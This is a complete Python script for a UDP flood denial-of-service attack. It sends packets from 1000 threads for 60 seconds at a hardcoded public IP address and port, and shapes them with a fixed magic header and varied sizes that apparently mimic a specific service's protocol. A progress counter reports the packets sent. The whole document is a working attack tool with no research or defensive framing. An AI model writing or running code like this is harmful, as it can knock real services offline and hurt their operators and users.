import socket, random, threading, time, struct

TARGET   = "34.0.15.204"
PORT     = 28992
DURATION = 60
THREADS  = 1000

MAGIC = bytes.fromhex("452ab70f")
SIZES = [9,10,12,14,16,20,22,23,24,27,28,29,30,31,32,33,34,36,38,40,42,50,51,53,56,57,59,66,69,77,84,87,93,94,104,120,125]

sent = [0]

def build_packet():
    sz = random.choice(SIZES)
    seq = struct.pack('>I', random.randint(0, 0xFFFFFF))
    body = random.randbytes(max(0, sz - 8))
    return MAGIC + seq + body

def flood():
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 65536)
    end = time.time() + DURATION
    while time.time() < end:
        try:
            sock.sendto(build_packet(), (TARGET, PORT))
            sent[0] += 1
        except:
            pass
    sock.close()

def stats():
    start = time.time()
    while time.time() - start < DURATION:
        time.sleep(5)
        print(f"[*] sent: {sent[0]:,} packets")

print(f"[*] {TARGET}:{PORT} | {DURATION}s | {THREADS} threads")
threading.Thread(target=stats, daemon=True).start()
for _ in range(THREADS):
    threading.Thread(target=flood, daemon=True).start()
time.sleep(DURATION + 2)
print(f"[*] done — total: {sent[0]:,}")
